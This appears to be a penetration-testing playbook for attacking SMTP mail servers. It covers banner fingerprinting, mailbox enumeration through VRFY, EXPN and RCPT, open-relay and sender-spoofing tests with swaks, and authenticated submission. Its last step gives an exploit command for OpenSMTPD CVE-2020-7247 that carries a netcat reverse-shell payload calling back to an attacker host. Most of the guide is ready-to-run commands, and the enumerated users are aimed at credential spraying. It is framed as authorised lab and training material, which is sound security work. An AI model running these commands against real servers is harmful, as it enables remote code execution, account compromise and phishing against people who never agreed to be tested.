> **Purpose:** SMTP is a username oracle and sometimes a direct path to code execution. Fingerprint the MTA, read the banner, enumerate mailboxes, test relay, and only then look at the version for a known remote exploit. A mailbox list is also a credential-spraying input for every other service.

## Detect SMTP

### Step 01 — Fingerprint the mail service

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -Pn -sV -sC -p25,465,587 <TARGET_IP>
nmap -p25 --script smtp-commands,smtp-open-relay <TARGET_IP>
nc -nv <TARGET_IP> 25
```

**Look for:** the `220` greeting, the software and version, `STARTTLS`, and whether the server advertises `VRFY`, `EXPN`, or `AUTH`.
**Decision:** a version with a known CVE → Step 08. `VRFY` advertised → Step 03. Only submission ports open → Step 06.
**Next:** Step 02.
**Common mistake:** treating port 465 (implicit TLS) as plain SMTP. It needs `-tls-on-connect`, not `STARTTLS`.
**Evidence:** the banner, the nmap script output, and the advertised verb list.

### Step 02 — Map the mail domain

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
host -t MX <DOMAIN>
dig mx <DOMAIN> | grep "MX" | grep -v ";"
dig +short TXT <DOMAIN> | grep -i spf
dig +short TXT _dmarc.<DOMAIN>
nmap -p25 --script smtp-open-relay --script-args smtp-open-relay.domain=<DOMAIN> <TARGET_IP>
```

**Look for:** the exchange host, an SPF record ending in `~all` or `+all`, and the DMARC policy.
**Decision:** the MX points at your target → enumerate the same host. SPF is permissive → spoofed delivery in Step 05 is worth testing.
**Next:** Step 03.
**Common mistake:** enumerating a random host instead of the MX. The exchange is the server that actually owns the mailboxes.
**Evidence:** the MX, SPF, and DMARC records.

## Anonymous access

### Step 03 — Run a raw SMTP conversation

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nc -nv <TARGET_IP> 25
```

```text
EHLO <DOMAIN>
VRFY root
VRFY this-user-cannot-exist
EXPN staff
MAIL FROM:<probe@<DOMAIN>>
RCPT TO:<<USERNAME>@<DOMAIN>>
QUIT
```

**Look for:** `250` for an existing mailbox, `550 5.1.1` for an unknown one, and `252` when the server refuses to answer.
**Decision:** a usable oracle → Step 04. All three verbs disabled → use RCPT with a known domain, or move on.
**Next:** Step 04.
**Common mistake:** typing verbs before reading the `220` banner, or skipping `EHLO`. Some MTAs reject commands until the extended hello completes.
**Evidence:** the response for one known-good and one known-bad address.

### Step 04 — Enumerate mailboxes

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
smtp-user-enum -M VRFY -U <USERLIST> -t <TARGET_IP>
smtp-user-enum -M RCPT -U <USERLIST> -D <DOMAIN> -t <TARGET_IP>
smtp-user-enum -M EXPN -U <USERLIST> -t <TARGET_IP>
smtp-user-enum -M RCPT -u random-9f2x@<DOMAIN> -t <TARGET_IP>
```

**Look for:** `exists` lines and a catch-all probe that returns the same answer for a random address.
**Decision:** real users found → spray or password-attack them on the Passwords page. Catch-all → the oracle is useless; filter by response time or move on.
**Next:** Step 05 or credential attacks.
**Common mistake:** trusting hits without the catch-all probe. Many servers answer `250` for every recipient.
**Evidence:** the `exists` lines and the catch-all result.

### Step 05 — Test relay and spoofed delivery

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
nmap -p25 -Pn --script smtp-open-relay <TARGET_IP>
swaks --to <USERNAME>@<DOMAIN> --server <TARGET_IP> --from test@<DOMAIN>
swaks --to <USERNAME>@example.com --from ceo@<DOMAIN> --server <TARGET_IP> --header 'Subject: Relay test' --body 'relay proof'
swaks --from notifications@<DOMAIN> --to <USERNAME>@<DOMAIN> --header 'Subject: Company Notification' --body 'Proof of internal spoofing' --server <TARGET_IP>
```

**Look for:** a message accepted for an external recipient without authentication, or a spoofed internal sender that lands in the inbox.
**Decision:** relay works → the mail server is a phishing primitive; record it and stop. Relay denied but spoofing accepted → internal phishing is still possible.
**Next:** evidence capture.
**Common mistake:** confusing an open relay with an accepted spoof. Many servers accept a spoofed `MAIL FROM` but still refuse to forward to an external domain.
**Evidence:** the full transaction and the delivered message headers.

### Step 06 — Authenticate to submission

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
swaks --to <USERNAME>@<DOMAIN> --from <USERNAME>@<DOMAIN> --server <TARGET_IP>:587 --tls --auth LOGIN --auth-user <USERNAME> --auth-password '<PASSWORD>'
swaks --to <USERNAME>@<DOMAIN> --server <TARGET_IP>:465 -tls-on-connect --auth LOGIN --auth-user <USERNAME> --auth-password '<PASSWORD>'
openssl s_client -starttls smtp -connect <TARGET_IP>:587
```

**Look for:** `235 Authentication succeeded` and a queued message.
**Decision:** success → the account can send mail; use it to prove impact, not to spam. Failure → the credential may still be valid for IMAP, VPN, or SMB.
**Next:** reuse the credential elsewhere.
**Common mistake:** sending a real phishing campaign in a lab. One message to your own mailbox is enough proof.
**Evidence:** the authentication result and the message ID.

## Exploit

### Step 07 — Check for the OpenSMTPD RCE

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the target must run OpenSMTPD 6.6.1 or earlier and accept mail for a local recipient. `searchsploit` and `python3` are used locally; the exploit script is not bundled with Kali.

```bash
nc -nv <TARGET_IP> 25
searchsploit opensmtpd
```

**Look for:** an `OpenSMTPD` banner with a version before `6.6.2p1`.
**Decision:** version is vulnerable → Step 08. Version is patched or the MTA is Postfix/Exim → stop; this exploit does not apply.
**Next:** Step 08.
**Common mistake:** firing the exploit at every port 25. Confirm the product and version from the banner first.
**Evidence:** the banner and the CVE reference.

### Step 08 — Trigger CVE-2020-7247

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an unpatched OpenSMTPD and a working exploit script (EDB-48051 / EDB-48140). Only run this against a lab target you own.

```bash
python3 cve-2020-7247_exploit.py <TARGET_IP> 25 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER_IP> <LOCAL_PORT> >/tmp/f'
nc -lvnp <LOCAL_PORT>
```

**Look for:** a callback on your listener as the OpenSMTPD service account.
**Decision:** shell obtained → capture proof and stop. No callback → the address parser may be patched; do not retry blindly.
**Next:** local enumeration.
**Common mistake:** aiming at a hardened target outside the lab. This is a destructive, version-specific exploit; confirm scope first.
**Evidence:** the exploit command, the callback, and `id`.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Port 25 open | Banner and `EHLO` (Steps 01-03) | Start a password brute force |
| `VRFY` answers | Enumerate (Step 04) | Trust hits without a catch-all probe |
| `252` for every name | Use RCPT with a real domain | Conclude no users exist |
| Open relay | Record it (Step 05) | Send bulk mail |
| Submission auth works | Prove one delivery (Step 06) | Reuse the account for spam |
| OpenSMTPD 6.6.1 | CVE-2020-7247 (Steps 07-08) | Try it on Postfix or Exim |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Banner never arrives | Port filtered or wrong TLS mode | Try `465` with `-tls-on-connect` |
| `VRFY` returns `252` | Server refuses to confirm | Use `RCPT TO` with a known domain |
| Every recipient accepted | Catch-all mailbox | Compare a random address, then stop |
| `swaks` TLS error | Self-signed or old cipher | Add `--tls-verify` off, or test port 25 first |
| AUTH fails on 587 | Wrong auth mechanism | Try `PLAIN`, `LOGIN`, or `CRAM-MD5` |

## Evidence

- The banner and version that identify the MTA.
- The MX, SPF, and DMARC records.
- The username-oracle responses and the catch-all probe.
- The relay or spoof transaction with its message headers.
- For the RCE: the version, exploit command, callback, and `id` output.

## References

- `man smtp-user-enum`, `swaks --help`.
- OpenSMTPD CVE-2020-7247: <https://nvd.nist.gov/vuln/detail/CVE-2020-7247>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `swaks` and `smtp-user-enum`. No mail server was contacted, so every step is **Documented**. The OpenSMTPD exploit is marked **Advanced** and must only be used against an authorised lab target.
